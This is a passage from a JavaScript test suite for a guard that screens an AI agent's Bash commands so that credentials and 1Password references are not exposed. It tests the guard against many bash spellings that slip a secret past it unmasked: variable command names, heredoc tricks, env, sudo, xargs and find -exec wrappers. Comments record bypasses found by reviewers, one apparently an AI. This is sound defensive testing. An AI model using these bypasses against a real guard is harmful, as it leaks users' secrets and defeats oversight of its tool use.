  const sources = ['journal.js', 'reference-runtime.js', 'references.js', 'prompt-storage-host.js'].map((name) => readFileSync(new URL(name, import.meta.url), 'utf8')).join('\n');
  for (const phrase of ['2026-09-21', 'fs.write', 'OP_ACCOUNT', '13-character', 'positional argv']) assert.match(sources, new RegExp(phrase.replace('.', '\\.')));
});
await test('D17 history storage returns immediately after successful repair', async () => {
  const raw = `ghp_${'h'.repeat(36)}`;
  setFile(historyPath, `${JSON.stringify({ display: raw, pastedContents: {} })}\n`);
  let sleeps = 0;
  onSleep = async () => { sleeps += 1; };
  await prompt($, { text: raw, origin: { kind: 'composer' } }, async () => ({}));
  onSleep = undefined;
  assert.equal(sleeps, 0, 'successful history repair kept retrying');
});
// LAST on purpose: it fills the failure memory, then empties it again by moving the clock.
await test('V31 a command using our forms never runs a program whose name the guard cannot read literally, wherever bash reads a command name', async () => {
  // Reviewer at d1814348: `case x in x) "$CMD" "$VERB" secret:file:/tmp/wt-env/R;; esac` bound R's value, then ran
  // whatever $CMD named - `op read` on that value - unprefetched, and its output reached the result
  // unmasked. A function body, a leading numbered redirection and `time -p` did the same. The table
  // is GENERATED: every place bash reads a command name x every non-literal spelling must refuse; the
  // same places with a LITERAL command name and a non-literal ARGUMENT must pass untouched.
  testEnv.set('WT_V31_REF', 'wt-v31-bound-value');
  const form = 'secret:file:/tmp/wt-env/WT_V31_REF';
  // [before, after, bash sanity]: `<name>` goes between before and after.
  const positions = [
    ['', ''], ['true; ', ''], ['true && ', ''], ['false || ', ''], ['true | ', ''], ['true |& ', ''], ['true & ', ''], ['true\n', ''],
    ['( ', ' )'], ['{ ', '; }'], ['echo "$(', ')"'], ['x=$(', ')'], ['cat <(', ')'], ['echo "$(true; ', ')"'], ['echo "$(( 1 + 2 ))" "$(', ')"'],
    ['! ', ''], ['time ', ''], ['time -p ', ''], ['time -p -- ', ''], ['time -- ', ''], ['! time -p ', ''],
    ['coproc ', '; wait'], ['coproc NAME { ', '; }; wait'], ['coproc NAME ( ', ' ); wait'],
    ['if ', '; then :; fi'], ['if true; then ', '; fi'], ['if false; then :; else ', '; fi'], ['if false; then :; elif ', '; then :; fi'],
    ['while ', '; do break; done'], ['until ', '; do :; done'], ['for i in 1; do ', '; done'], ['for i in 1\ndo\n', '\ndone'], ['for (( i = 0; i < 1; i++ )); do ', '; done'],
    ['while false; do :; done; ', ''], ['[[ -n x && -n y ]] && ', ''], ['(( 1 )) && ', ''],
    ['case x in x) ', ';; esac'], ['case x in (x) ', ';; esac'], ['case "$v" in *) ', ';; esac'], ['case x in y) :;; x) ', ';; esac'],
    ['case x in y) :;& x) ', ';; esac'], ['case x in x) :;;& *) ', ';; esac'], ['case x in y|x) ', ';; esac'], ['case x in\nx)\n', '\n;;\nesac'],
    ['case x in x) ', '\nesac'], ['case x in x) true; ', ';; esac'], ['case $(echo x) in x) ', ';; esac'], ['echo "$(case x in x) ', ';; esac)"'],
    ['f() { ', '; }; f'], ['f () { ', '; }; f'], ['function f { ', '; }; f'], ['function f() { ', '; }; f'], ['f() ( ', ' ); f'], ['f() {\n', '\n}\nf'],
    ['2>/dev/null ', ''], ['>/dev/null ', ''], ['</dev/null ', ''], ['2>&1 ', ''], ['&>/dev/null ', ''], ['>|/dev/null ', ''], ['{fd}>/dev/null ', ''], ['3</dev/null ', ''],
    ['A=1 ', ''], ['A=1 B=2 ', ''], ['A+=1 ', ''], ['A=1 2>/dev/null ', ''], ['2>/dev/null A=1 ', ''], ['a=(x y) ', ''],
    ['exec ', ''], ['command ', ''], ['command -p ', '', false], ['exec -a name ', ''],
  ];
  // Method diversity: real bash confirms that each position IS a command name - a marker program
  // placed there runs. A position bash did not read as a command name would make the table vacuous.
  let directory;
  try { directory = mkdtempSync(join(tmpdir(), 'wt-secret-guard-v31-')); } catch (error) {
    if (['EACCES', 'EROFS', 'ENOENT'].includes(error?.code)) throw new SkipTest(`writable temporary directory unavailable (${error.code})`);
    throw error;
  }
  try {
    writeFileSync(join(directory, 'mark'), '#!/bin/sh\nprintf MARK >&9\n', { mode: 0o755 });
    const notCommands = [];
    const darwinUnsupported = /^(?:true \|&|time (?:-p )?--|coproc\b|case x in [^)]*\) :;&|case x in x\) :;;&|echo "\$\(case|\{fd\}>)/;
    for (const [before, after, sane = true] of positions) {
      if (!sane || (process.platform === 'darwin' && darwinUnsupported.test(before))) continue;
      const ran = spawnSync('bash', ['-c', `exec 9>&1; ${before}mark${after}`], { encoding: 'utf8', cwd: directory, env: bashEnvironment(directory) });
      if (!ran.stdout.includes('MARK')) notCommands.push(`${JSON.stringify(`${before}<name>${after}`)}: ${ran.stderr.trim()}`);
    }
    assert.deepEqual(notCommands, [], 'bash did not read a command name at these positions');
  } finally { rmSync(directory, { recursive: true, force: true }); }
  const run = async (command) => {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    return { result, received };
  };
  const nonLiteral = ['"$CMD"', '$CMD', '${CMD}', '"${CMD}"', '$(printf op)', '"$(printf op)"', '{op,}', '/usr/bin/o?', '~/op', '"$CMD"x', 'o"$X"p', 'op$(printf x)'];
  const ran = [];
  for (const [before, after] of positions) {
    for (const name of nonLiteral) {
      const command = `${before}${name} "$VERB" ${form}${after}`;
      const { result, received } = await run(command);
      if (received !== undefined || !/command name/i.test(result?.deny ?? '')) ran.push(`${JSON.stringify(command)} -> ${received === undefined ? result?.deny : 'EXECUTED'}`);
    }
  }
  assert.deepEqual(ran, [], 'a non-literal command name beside our form was not refused');
  // Round 11 allow-list: a LITERAL command name passes only where the command stays simple commands
  // joined by ; && || | & or a newline (redirections, assignments, exec/command allowed). In every
  // compound position - case, if, loops, functions, subshells, braces, $( ), coproc, time, !, |& - it
  // is refused too: the guard no longer places command names inside grammar it does not accept.
  const simple = new Set(['', 'true; ', 'true && ', 'false || ', 'true | ', 'true & ', 'true\n', '2>/dev/null ', '>/dev/null ', '</dev/null ', '2>&1 ', '&>/dev/null ',
    '>|/dev/null ', '{fd}>/dev/null ', '3</dev/null ', 'A=1 ', 'A=1 B=2 ', 'A+=1 ', 'A=1 2>/dev/null ', '2>/dev/null A=1 ', 'exec ', 'command ', 'command -p ', 'exec -a name ']);
  const literal = ['printf', '"printf"', "pr'in'tf", '/usr/bin/printf'];
  const wrong = [];
  for (const [before, after] of positions) {
    for (const name of literal) {
      const command = `${before}${name} "$VERB" ${form}${after}`;
      const { result, received } = await run(command);
      const passed = !result?.deny && received !== undefined;
      if (passed !== simple.has(before)) wrong.push(`${JSON.stringify(command)} -> ${passed ? 'PASSED' : result?.deny}`);
    }
  }
  assert.deepEqual(wrong, [], 'a literal command name passed outside the allow-list, or was refused inside it');
  // Where the model cannot place every command name, a command using our forms is refused, not guessed.
  for (const command of [`case x in x) printf %s ${form}`, `printf %s ${form};; true`, `case x y in x) printf %s ${form};; esac`, `function ; printf %s ${form}`]) {
    const { result, received } = await run(command);
    assert.equal(received, undefined, `syntax the guard cannot place ran beside our form: ${JSON.stringify(command)}`);
    assert.match(result?.deny ?? '', /refused/i, command);
  }
});
await test('V32 a value the guard substituted is masked in that command output whatever its kind', async () => {
  // Reviewer at d1814348: once a credential UUID was detected and tokenised, `printf %s <token>` printed
  // it back unmasked, because a known credential UUID is kept out of unconditional masking - UUIDs are
  // ordinary run ids elsewhere. A value WE put into the command is never ordinary in its output.
  const run = (command) => bash($, { tool: 'Bash', command }, async (event) => {
    const out = spawnSync('bash', ['-c', event.command], { encoding: 'utf8', env: bashEnvironment() }).stdout;
    return { result: { stdout: out, stderr: '' }, text: out };
  });
  const credentialUuid = '9f1c2d3e-4b5a-4c6d-8e7f-0a1b2c3d4e5f';
  const detected = await call('print-config', `${'api'}_key = "${credentialUuid}"`);
  const uuidToken = detected.text.match(/secret:credential-uuid#[a-f0-9]{6}/)?.[0];
  assert(uuidToken, `fixture precondition: the credential UUID was not tokenised: ${detected.text}`);
  const tokens = [
    [uuidToken, credentialUuid],
    [tokenize('email', 'v32-person@example.org'), 'v32-person@example.org'],
    [tokenize('ip-address', '203.0.113.77'), '203.0.113.77'],
  ];
  for (const [token, value] of tokens) {
    for (const command of [`printf %s ${token}`, `printf '%s\\n' "${token}" '${token}'`]) {
      const result = await run(command);
      assert.equal(result?.deny, undefined, `the token was refused: ${command} -> ${result?.deny}`);
      assert.equal(result.text.includes(value), false, `a value the guard substituted reached the output raw: ${command}`);
    }
  }
});
await test('V33 the heredoc end matches bash exactly, and an uncertain heredoc refuses a command using our forms', async () => {
  // Reviewer at d1814348: in an UNQUOTED heredoc bash removes backslash-newline BEFORE it compares a
  // line with the delimiter, so `text\` + `EOF` does not end the body. The guard ended it there and
  // expanded the next line's reference - whose value then reached `cat > file`.
  const reference = 'op:/' + '/Private/heredoc/continued';
  for (const form of [reference, 'secret:file:/tmp/wt-env/GH_TOKEN']) {
    const command = `cat > /tmp/brief.md <<EOF\ntext\\\nEOF\n${form}\nEOF`;
    const spawned = [];
    const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
    let received;
    const result = await bash(runtime, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(spawned.length, 0, `a reference bash reads as heredoc text was prefetched: ${JSON.stringify(command)}`);
    assert.equal(result?.deny, undefined, `a heredoc bash delimits exactly was refused: ${JSON.stringify(command)} -> ${result?.deny}`);
    assert.equal(received, command, `a reference bash reads as heredoc text was expanded: ${JSON.stringify(command)}`);
  }
  // Differential against real bash: for every shape, the guard's idea of where the body ends is
  // bash's, or the guard says it cannot tell (and then refuses a command that uses our forms).
  const { lex } = await import('./references.js');
  const openers = [];
  for (const operator of ['<<', '<<-']) for (const delimiter of ['EOF', "'EOF'", '"EOF"', '\\EOF', 'E"O"F']) openers.push(`cat ${operator}${delimiter}`);
  const bodies = [[], ['text'], ['text\\'], ['text\\\\'], ['text\\\\\\'], ['\ttext\\'], ['\\'], ['EO\\'], ['\tEO\\'], ['text\\', 'more\\']];
  const closers = ['EOF', '\tEOF', ' EOF', 'F', '\tF', 'EOF\\'];
  const mismatches = [];
  let compared = 0;
  const scripts = [];
  for (const opener of openers) for (const body of bodies) for (const closer of closers) {
    scripts.push([opener, ...body, closer, `printf RAN-${scripts.length}-`, 'EOF', 'printf TAIL', ''].join('\n'));
  }
  // ONE bash process, no fork: every shape in its own `{ }` group, its `cat` replaced by a builtin
  // printer. Each shape closes on its final `EOF` line, so the next one parses from a clean state; the
  // per-shape marker says what bash did with that line. A minimal PATH: lines bash runs as commands
  // (`EOF`, `F`) are looked up and not found, and a long PATH made that lookup the whole cost (600
  // lookups over WSL's /mnt/c entries took 8 s; 0.15 s here). Checked equal to 600 separate `bash -c`
  // runs: 0 disagreements over 600 shapes.
  const printer = 'c() { while IFS= read -r line || [ -n "$line" ]; do printf "%s\\n" "$line"; done; }\n';
  const out = spawnSync('bash', ['-s'], { encoding: 'utf8', env: bashEnvironment(), input: printer + scripts.map((script) => `{\n${script.replace(/^cat /, 'c ')}}\n`).join('') }).stdout;
  scripts.forEach((script, index) => {
    const marker = `RAN-${index}-`;
    const bashBody = out.includes(`printf ${marker}`);
    assert(bashBody || out.includes(marker), `bash did neither print nor run the marker: ${JSON.stringify(script)}`);
    const lexed = lex(script);
    if (!lexed.complete || lexed.uncertain) return;
    compared += 1;
    const guardBody = /^heredoc/.test(lexed.context[script.indexOf(`printf ${marker}`)]);
    if (guardBody !== bashBody) mismatches.push(`${JSON.stringify(script)}: bash ${bashBody ? 'body' : 'command'}, guard ${guardBody ? 'body' : 'command'}`);
  });
  assert.deepEqual(mismatches, [], 'the guard delimits a heredoc differently from bash');
  // Every shape here has a plain delimiter the guard must place: "uncertain" is not an exit for them.
  assert.equal(compared, openers.length * bodies.length * closers.length, 'the guard called a plain heredoc uncertain');
  // A heredoc whose end the guard cannot place with certainty refuses a command using our forms.
  for (const command of [
    "cat <<$'EOF'\nbody\nEOF\nprintf %s secret:file:/tmp/wt-env/GH_TOKEN\n$'EOF'",
    'echo "$(cat <<EOF\nbody\nEOF)"; printf %s secret:file:/tmp/wt-env/GH_TOKEN',
    'cat <<EOF\nbody\nprintf %s secret:file:/tmp/wt-env/GH_TOKEN',
  ]) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(received, undefined, `an uncertain heredoc beside our form executed: ${JSON.stringify(command)}`);
    assert.match(result?.deny ?? '', /refused/i, command);
  }
});
await test('V35 the source-keyword exemption covers a NAME value, never a quoted literal', async () => {
  // Reviewer at d1814348: `cat config.js` printing `const <credential name> = '<literal>';` passed
  // unmasked - the keyword exemption (const, let, export ...) applied before the round-8 rule that a
  // quoted literal is never exempt.
  const value = `kw-literal-${'credential'}7Q`;
  const lines = [
    `const pass${'word'} = '${value}';`,
    `let tok${'en'} = "${value}"`,
    `export const sec${'ret'} = '${value}'`,
    `var pass${'word'}='${value}'`,
    `const dir = '/tmp'; const tok${'en'} = '${value}'`,
    `+ const sec${'ret'} = "${value}";`,
  ];
  for (const line of lines) {
    const result = await call('cat config.js', line);
    assert.equal(result.text.includes(value), false, `a quoted literal survived the keyword exemption: ${line}`);
  }
  // A NAME value keeps the exemption: source that passes a variable is not a credential.
  for (const source of [`const tok${'en'} = fallbackToken;`, `export const pass${'word'} = options.pass${'word'};`]) {
    assert.equal((await call('cat config.js', source)).text, source, `source passing a name was scrubbed: ${source}`);
  }
});
await test('V37 ordinary commands using our forms are not refused for the syntax around them', async () => {
  // Eight of these were refused at d1814348: a `${NAME}` frame counted its own brace and never closed,
  // so everything after it read as unsupported, and a lone `[` or `[[` read as a glob command name.
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  // Still inside the round 11 allow-list: must pass.
  const rows = [
    `[ -n "$X" ] && printf %s ${form}`, `printf %s "\${HOME}" ${form}`, `printf '%s\\n' ${form} | grep -c . >/dev/null`,
    `cat <<EOF | printf %s ${form}\nbody\nEOF`, `test -n "$Y" && curl -u ${form} "$URL"`,
    `find . -name '*.js' -exec grep -l x {} + ; printf %s ${form}`, `printf %s ${form} 2>&1 | tee /tmp/log`,
    `command -v "$tool" >/dev/null && printf %s ${form}`, `command -V "$tool"; printf %s ${form}`,
  ];
  const refused = [];
  for (const command of rows) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (result?.deny || received === undefined) refused.push(`${JSON.stringify(command)} -> ${result?.deny}`);
  }
  assert.deepEqual(refused, [], 'an ordinary command using our forms was refused');
  // Passed through round 10, refused by the round 11 allow-list - the trade the arbiter decided on,
  // locked so it stays a decision and never drifts either way unnoticed.
  const traded = [
    `for f in *.txt; do printf %s ${form}; done`, `if [ "$a" = b ]; then printf %s ${form}; fi`, `x=$(printf %s ${form}); echo "$x"`,
    `echo "$(date +%s)" ${form}`, `while read -r line; do printf %s ${form}; done < /tmp/in`, `[[ "$a" == b* ]] && printf %s ${form}`,
    `(( n > 1 )) || printf %s ${form}`, `arr=(a "$b"); printf %s ${form} "\${arr[@]}"`, `echo \${#X} ${form}`, `{ printf %s ${form}; } > /tmp/out`,
    `time printf %s ${form}`, `echo "\${X:-default}" ${form}`, `echo "\${X#pre}" ${form}`, `echo "$(case x in x) echo y;; esac)" ${form}`,
  ];
  const ran = [];
  for (const command of traded) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (!result?.deny || received !== undefined) ran.push(JSON.stringify(command));
  }
  assert.deepEqual(ran, [], 'a command outside the allow-list ran beside our form');
});
await test('V38 a command using our forms never runs, through a listed external wrapper, a program whose name the guard cannot read literally', async () => {
  // Round 9 left external wrappers out of scope: `env "$CMD" "$VERB" secret:file:/tmp/wt-env/R` still ran $CMD. Each
  // listed wrapper is parsed with its real option grammar (read on this machine: GNU coreutils 9.4 env,
  // timeout, nice, nohup, stdbuf, chroot; util-linux 2.39.3 setsid, ionice, taskset; sudo 1.9.15p5;
  // GNU findutils 4.9.0 xargs and find; doas is not installed here). The table is GENERATED:
  // wrapper x option shape x non-literal spelling must refuse; the same shapes with a literal command
  // and a non-literal ARGUMENT must pass untouched.
  testEnv.set('WT_V38_REF', 'wt-v38-bound-value');
  const form = 'secret:file:/tmp/wt-env/WT_V38_REF';
  // [before, after, bash sanity]: `<name>` goes between before and after. sudo, doas and chroot need
  // privileges or are absent, so bash cannot confirm them here.
  const positions = [
    ['env ', ''], ['env -i PATH="$PATH" ', ''], ['env - PATH="$PATH" ', ''], ['env -u HOME ', ''], ['env -uHOME ', ''], ['env --unset=HOME ', ''],
    ['env --unset HOME ', ''], ['env --uns=HOME ', ''], ['env -C /tmp ', ''], ['env --chdir=/tmp ', ''], ['env A=1 ', ''], ['env -i PATH="$PATH" A=1 B="$x" ', ''],
    ['env -- A=1 ', ''], ['env -v ', ''], ['env --ignore-signal=INT ', ''], ['env -iv PATH="$PATH" ', ''],
    ['timeout 5 ', ''], ['timeout -k 1 5 ', ''], ['timeout -k1 5 ', ''], ['timeout --kill-after=1 5 ', ''], ['timeout -s KILL 5 ', ''],
    ['timeout --signal KILL 5 ', ''], ['timeout --sig=KILL 5 ', ''], ['timeout --preserve-status 5 ', ''], ['timeout --foreground -v 5 ', ''], ['timeout -- 5 ', ''],
    ['nice ', ''], ['nice -n 5 ', ''], ['nice -n5 ', ''], ['nice --adjustment=5 ', ''], ['nice -5 ', ''], ['nice -- ', ''],
    ['nohup ', ''], ['nohup -- ', ''],
    ['stdbuf -oL ', ''], ['stdbuf -o L ', ''], ['stdbuf --output=L ', ''], ['stdbuf -i0 -e0 ', ''],
    ['setsid -w ', ''], ['setsid --wait ', ''], ['setsid -cw ', '', false],
    ['sudo ', '', false], ['sudo -u root ', '', false], ['sudo -uroot ', '', false], ['sudo -nu root ', '', false], ['sudo --user=root ', '', false],
    ['sudo -E ', '', false], ['sudo -g adm -u app ', '', false], ['sudo -- ', '', false], ['sudo --preserve-env=HOME ', '', false],
    ['doas ', '', false], ['doas -u root ', '', false], ['doas -n ', '', false],
    ['chroot / ', '', false], ['chroot --userspec=0:0 / ', '', false], ['chroot --skip-chdir / ', '', false],
    ['ionice -c 3 ', ''], ['ionice -c3 ', ''], ['ionice --class 3 ', ''], ['ionice -c 2 -n 7 ', ''], ['ionice -t ', ''],
    ['taskset 1 ', ''], ['taskset -c 0 ', ''], ['taskset -a 1 ', ''],
    ['echo x | xargs ', ''], ['echo x | xargs -0 ', ''], ['echo x | xargs -n 1 ', ''], ['echo x | xargs -n1 -P 2 ', ''], ['echo x | xargs -I X ', ''],
    ['echo x | xargs -r ', ''], ['echo x | xargs --max-args=1 ', ''], ['echo x | xargs -l ', ''], ['echo x | xargs -e ', ''],
    ['find . -maxdepth 0 -exec ', ' {} \\;'], ['find . -maxdepth 0 -exec ', ' {} +'], ['find . -maxdepth 0 -execdir ', " ';'"],
    ['find . -maxdepth 0 -name x -o -exec ', ' {} \\;'], ['find . -maxdepth 0 -exec true \\; -exec ', ' {} \\;'],
    // Chains: a wrapper's command may itself be a wrapper.
    ['env A=1 timeout 5 nice ', ''], ['sudo -u root env -i ', '', false], ['nohup setsid -w ', ''], ['exec env ', ''], ['command timeout 5 ', ''],
    ['time -p nice -n 1 ', ''], ['find . -maxdepth 0 -exec env A=1 ', ' {} \\;'], ['echo x | xargs timeout 5 ', ''], ['true && env ', ''], ['( timeout 5 ', ' )'],
    ['case x in x) nice ', ';; esac'], ['f() { stdbuf -oL ', '; }; f'], ['2>/dev/null env ', ''],
  ];
  let directory;
  try { directory = mkdtempSync(join(tmpdir(), 'wt-secret-guard-v38-')); } catch (error) {
    if (['EACCES', 'EROFS', 'ENOENT'].includes(error?.code)) throw new SkipTest(`writable temporary directory unavailable (${error.code})`);
    throw error;
  }
  try {
    writeFileSync(join(directory, 'mark'), '#!/bin/sh\nprintf MARK >&9\n', { mode: 0o755 });
    const notCommands = [];
    const darwinUnsupported = /^(?:env --(?:unset|uns=|chdir|ignore-signal)|timeout\b|nice --adjustment|stdbuf --output|setsid\b|ionice\b|taskset\b|echo x \| xargs -(?:l|e)\b|env A=1 timeout\b|nohup setsid\b|command timeout\b|echo x \| xargs timeout\b|\( timeout\b)/;
    const wrapperUtilities = ['timeout', 'nice', 'nohup', 'stdbuf', 'setsid', 'ionice', 'taskset', 'xargs', 'find'];
    const unavailableUtilities = new Set(wrapperUtilities.filter((utility) => spawnSync('bash', ['-c', `command -v ${utility}`], { env: bashEnvironment() }).status !== 0));
    for (const [before, after, sane = true] of positions) {
      // These rows describe GNU utilities that macOS does not ship. Their guard parsing is still
      // exercised below; only the impossible real-command sanity probe is skipped.
      if (!sane || (process.platform === 'darwin' && darwinUnsupported.test(before)) || wrapperUtilities.some((utility) => unavailableUtilities.has(utility) && new RegExp(`\\b${utility}\\b`).test(before))) continue;
      const ran = spawnSync('bash', ['-c', `exec 9>&1; ${before}mark${after}`], { encoding: 'utf8', cwd: directory, env: bashEnvironment(directory) });
      if (!ran.stdout.includes('MARK')) notCommands.push(`${JSON.stringify(`${before}<name>${after}`)}: ${ran.stderr.trim()}`);
    }
    assert.deepEqual(notCommands, [], 'bash did not run the wrapped command at these positions');
  } finally { rmSync(directory, { recursive: true, force: true }); }
  const run = async (command) => {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    return { result, received };
  };
  const nonLiteral = ['"$CMD"', '$CMD', '${CMD}', '"${CMD}"', '$(printf op)', '"$(printf op)"', '{op,}', '/usr/bin/o?', '~/op', '"$CMD"x', 'o"$X"p', 'op$(printf x)'];
  const ran = [];
  for (const [before, after] of positions) {
    for (const name of nonLiteral) {
      const command = `${before}${name} "$VERB" ${form}${after}`;
      const { result, received } = await run(command);
      if (received !== undefined || !/command name/i.test(result?.deny ?? '')) ran.push(`${JSON.stringify(command)} -> ${received === undefined ? result?.deny : 'EXECUTED'}`);
    }
  }
  assert.deepEqual(ran, [], 'a non-literal command behind a listed wrapper, beside our form, was not refused');
  // Round 11 allow-list: behind a listed wrapper a literal command passes, except in the four compound
  // positions of this table, which the allow-list refuses whatever the command.
  // Round 12 adds the positions where a word from the wrapper to its command is expanded (env's
  // `PATH="$PATH"`), and every find position: the literal rows pass a non-literal argument ("$VERB") and
  // every word of a find invocation must be plain.
  const compound = new Set(['time -p nice -n 1 ', '( timeout 5 ', 'case x in x) nice ', 'f() { stdbuf -oL ', 'env -i PATH="$PATH" ', 'env - PATH="$PATH" ',
    'env -i PATH="$PATH" A=1 B="$x" ', 'env -iv PATH="$PATH" ', 'find . -maxdepth 0 -exec ', 'find . -maxdepth 0 -execdir ', 'find . -maxdepth 0 -name x -o -exec ',
    'find . -maxdepth 0 -exec true \\; -exec ', 'find . -maxdepth 0 -exec env A=1 ']);
  const literal = ['printf', '"printf"', "pr'in'tf", '/usr/bin/printf'];
  const wrong = [];
  for (const [before, after] of positions) {
    for (const name of literal) {
      const command = `${before}${name} "$VERB" ${form}${after}`;
      const { result, received } = await run(command);
      const passed = !result?.deny && received !== undefined;
      // Round 13: xargs is refused beside our forms outright (its input becomes words of its command).
      if (passed === (compound.has(before) || before.includes('| xargs'))) wrong.push(`${JSON.stringify(command)} -> ${passed ? 'PASSED' : result?.deny}`);
    }
  }
  assert.deepEqual(wrong, [], 'a literal command behind a listed wrapper was refused, or passed in a compound position');
  // A command the wrapper takes from somewhere the guard cannot read, or a grammar it cannot place:
  // refused beside our forms.
  for (const command of [
    `find . -exec {} \\; ; printf %s ${form}`, `echo x | xargs -I{} {} ${form}`, `echo x | xargs -i {} ${form}`, `echo x | xargs -I R R ${form}`,
    `env -S 'printf %s' ${form}`, `env --split-string='printf %s' ${form}`, `timeout --bogus 5 printf %s ${form}`, `nice -z printf %s ${form}`,
    `sudo -h host printf %s ${form}`, `echo x | xargs -Q printf %s ${form}`, `env --i printf %s ${form}`,
  ]) {
    const { result, received } = await run(command);
    assert.equal(received, undefined, `a command the guard cannot place ran beside our form: ${JSON.stringify(command)}`);
    assert.match(result?.deny ?? '', /command name|cannot place/i, command);
  }
});
await test('V39 ordinary commands through a listed wrapper pass, and the op read form behind a wrapper is validated beside our forms', async () => {
  const form = 'secret:file:/tmp/wt-env/GH_TOKEN';
  const rows = [
    `timeout 30 curl "$URL" -u ${form}`, `env -i PATH=/usr/bin printf %s ${form}`, `sudo -u app printf %s ${form}`, `nice -n 10 curl -u ${form} "$URL"`,
    `nohup curl -u ${form} "$URL" > /tmp/out 2>&1 &`, `find . -name '*.js' -exec grep -l x {} + ; printf %s ${form}`,
    `stdbuf -oL printf %s ${form} | tee /tmp/log`, `ionice -c 3 printf %s ${form}`, `taskset -c 0 printf %s ${form}`, `setsid -w printf %s ${form}`,
    `ionice -p "$PID"; printf %s ${form}`, `sudo -l; printf %s ${form}`, `env; printf %s ${form}`,
  ];
  const refused = [];
  for (const command of rows) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    if (result?.deny || received === undefined) refused.push(`${JSON.stringify(command)} -> ${result?.deny}`);
  }
  assert.deepEqual(refused, [], 'an ordinary command through a listed wrapper was refused');
  // Passed through round 11, refused by round 12's strict wrapper rule: an expanded word between a
  // wrapper and its command, or in a find invocation - the arbiter's trade, locked both ways.
  for (const command of [`echo "$x" | xargs printf %s ${form}`, `echo x | xargs; printf %s ${form}`, `find . -name "$pattern" -exec grep -l x {} + ; printf %s ${form}`, `timeout "$T" printf %s ${form}`, `env A="$x" printf %s ${form}`, `sudo -u "$USER" printf %s ${form}`]) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(received, undefined, `an expanded wrapper word ran beside our form: ${command}`);
    assert.match(result?.deny ?? '', /not a plain literal|xargs/, command);
  }
  // `op read` behind a wrapper, beside our forms, is the documented form and must be valid: otherwise it
  // runs op on a value the guard never prefetched. Without our forms it stays out of scope (V21).
  testEnv.set('WT_V39_REF', 'wt-v39-bound-value');
  for (const command of ['exec op read secret:file:/tmp/wt-env/WT_V39_REF', 'timeout 5 op read secret:file:/tmp/wt-env/WT_V39_REF', `env -i op read "$REF" ${form}`, `sudo -u app op read secret:file:/tmp/wt-env/WT_V39_REF`]) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(received, undefined, `an invalid op read behind a wrapper ran beside our form: ${command}`);
    assert.match(result?.deny ?? '', /refused/i, command);
  }
  const spawned = [];
  const runtime = { ...$, process: { run: async (argv, init) => { if (/^op(?:\.exe)?$/.test(argv[0])) spawned.push(argv); return $.process.run(argv, init); } } };
  let received;
  // Round 12: behind a wrapper the guard cannot replace `op` with a printer of the prefetched value, so
  // even the VALID literal form is refused there - before any prefetch.
  const valid = "timeout 5 op read 'op://vault/item/behind-timeout'";
  const result = await bash(runtime, { tool: 'Bash', command: valid }, async (event) => { received = event.command; return { text: 'ok' }; });
  assert.equal(received, undefined, 'the documented op read form behind a wrapper ran');
  assert.match(result?.deny ?? '', /behind a wrapper/);
  assert.equal(spawned.length, 0, 'the documented op read form behind a wrapper was prefetched');
});
await test('V40 the verify9 bypasses never run a command using our forms', async () => {
  // GPT-6 Astra at 5a2134a5, each a bash-grammar spelling the command-position model missed: nested
  // heredocs delimited in the wrong order and an empty delimiter (the reference reached `cat > file`),
  // a command substitution inside `${Y:-$(...)}`, an unquoted wrapper operand whose field splitting moves
  // the command position, and a find -exec command built from `{}`.
  testEnv.set('WT_V40_X', 'wt-v40-value');
  const form = 'secret:file:/tmp/wt-env/WT_V40_X';
  for (const command of [
    `cat > /tmp/brief.md <<OUT $(true <<IN\nOUT\nIN\n)\n${form}\nOUT`,
    `cat <<''\n${form}\n\n`,
    `printf %s "\${Y:-$("$CMD" "$VERB" "$REF")}" ${form}`,
    `timeout $T true; printf %s ${form}`,
    `find /usr/bin -maxdepth 0 -exec '{}/printf' %s ${form} \\;`,
  ]) {
    let received;
    const result = await bash($, { tool: 'Bash', command }, async (event) => { received = event.command; return { text: 'ok' }; });
    assert.equal(received, undefined, `a verify9 bypass executed: ${JSON.stringify(command)}`);
    assert.match(result?.deny ?? '', /refused/i, command);
  }
});
await test('V41 a token identifies exactly one value: no collision overwrites a vault entry', async () => {
  // Astra at 5a2134a5: in a fresh vault, environment values fixture-00001..fixture-03408 gave 01514 and
  // 03408 the same 6-hex token. The token then expanded to 03408, and 01514 was no longer masked.
  const vault = await import('./token-vault.js?v41-fresh');
  const issued = new Map();
  for (let at = 1; at <= 3408; at += 1) {
    const value = `fixture-${String(at).padStart(5, '0')}`;
    issued.set(value, vault.tokenize('environment', value));
  }
  const first = issued.get('fixture-01514'); const second = issued.get('fixture-03408');
  assert.notEqual(first, second, `the named pair shares a token: ${first}`);
  assert.equal(vault.knownTokens().get(first)?.value, 'fixture-01514', 'fixture-01514 no longer rehydrates from its token');
  assert.equal(vault.knownTokens().get(second)?.value, 'fixture-03408', 'fixture-03408 no longer rehydrates from its token');
  assert.equal(vault.substituteTokens(`a ${first} b ${second}`), 'a fixture-01514 b fixture-03408', 'rehydration mixed the pair up');
  // Masking is the vault replacing every known value: both must still be known.
  let text = 'fixture-01514 fixture-03408';
  for (const [token, entry] of vault.knownTokens()) text = text.split(entry.value).join(token);
  assert.equal(/fixture-0(?:1514|3408)/.test(text), false, `a member of the pair passes unmasked: ${text}`);
  // Generated: 12,000 more values - every token distinct, every value rehydrates from its own token.
  for (let at = 0; at < 12000; at += 1) issued.set(`v41-value-${at}`, vault.tokenize('environment', `v41-value-${at}`));
  const tokens = new Set(issued.values());
